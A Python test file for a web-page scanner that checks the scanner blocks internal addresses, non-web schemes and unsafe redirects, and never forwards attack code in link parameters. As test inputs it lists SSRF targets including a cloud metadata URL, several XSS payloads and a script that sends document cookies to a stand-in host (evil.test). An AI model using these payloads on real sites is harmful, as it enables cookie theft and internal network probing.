"""
Scanner safety: no internal addresses (SSRF), every redirect hop checked, and no attack ever sent.

Run:  python tests/test_security.py      (starts a stub website on a free local port)
"""
from support import StubSite, case, finish

import app as api                                       # noqa: E402
import detector                                         # noqa: E402
from fetcher import FetchError, fetch_page              # noqa: E402


def blocked_fetch(url):
    try:
        fetch_page(url); return False
    except FetchError as e:
        return "internal" in str(e) or "http" in str(e).lower()


def main():
    for u in ["http://127.0.0.1/", "http://localhost:5000/", "http://10.1.2.3/", "http://192.168.0.1/",
              "http://172.16.5.5/", "http://169.254.169.254/latest/meta-data/", "http://[::1]/", "http://0.0.0.0/"]:
        case(f"Internal address blocked: {u}", blocked_fetch(u))
    for u in ["file:///etc/passwd", "ftp://example.com/x", "javascript:alert(1)"]:
        case(f"Non-web scheme blocked: {u}", blocked_fetch(u))
    with StubSite() as site:
        case("Allowed local test app can be visited", fetch_page(f"{site.url}/normal")["status"] == 200)
        case("Redirect from an allowed page to an internal address is blocked", blocked_fetch(f"{site.url}/go-internal"))
        case("Fetcher records every redirect hop", len(fetch_page(f"{site.url}/go-around?q=a")["redirect_chain"]) == 3)
        c = api.app.test_client()
        for payload in ["<script>alert(1)</script>", "%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E", "javascript:alert(1)",
                        "%253Csvg%2520onload%253Dalert(1)%253E", "\"><svg/onload=alert(1)>"]:
            visit, withheld = detector.visit_url(f"{site.url}/?q={payload}&page=2")
            case(f"Code in a link parameter is never sent: {payload[:28]}", withheld == ["q"] and "q=" not in visit and "page=2" in visit, visit)
        before = len(site.received)
        c.post("/scan", json={"url": f"{site.url}/?q=<script>fetch('//evil.test/?c='+document.cookie)</script>"})
        case("Scanning an attack link sends one normal visit and no attack", not site.got_attack() and
             len(site.received) - before == 2, site.received[before:])        # the page + /.well-known/security.txt
        r = c.post("/scan", json={"url": f"{site.url}/go-internal"})
        case("A scan that is redirected to an internal address is refused", r.status_code == 422, r.get_json())
    www_retry()
    finish()


def www_retry():
    """Bare domains that only answer on www.: tried once on www., only when nothing answered at all."""
    import fetcher
    case("www. is added to a bare domain, never to localhost, IPs or internal names",
         fetcher.with_www("https://iitm.ac.in/a?b=1") == "https://www.iitm.ac.in/a?b=1"
         and not any(fetcher.with_www(u) for u in ("https://www.x.in/", "http://localhost:3000/", "http://10.0.0.1/", "http://intranet/")))
    real_open, tried = fetcher._open, []

    def fake(answer):
        def _open(url):
            tried.append(url)
            if url in answer:
                return answer[url]
            raise answer.get("error", fetcher.NotReachable)("The host name could not be found.")
        return _open
    try:
        fetcher._open = fake({"https://www.shop.in/": "page"})
        case("A bare domain nothing answers on is opened on www.", fetcher._open_any("https://shop.in/") == "page"
             and tried == ["https://shop.in/", "https://www.shop.in/"], tried)
        tried.clear(); fetcher._open = fake({"error": fetcher.FetchError, "https://www.shop.in/": "page"})
        try:
            fetcher._open_any("https://shop.in/"); retried = True
        except fetcher.FetchError:
            retried = len(tried) > 1
        case("An error page, timeout or blocked address is NOT retried on www.", not retried, tried)
    finally:
        fetcher._open = real_open


if __name__ == "__main__":
    main()
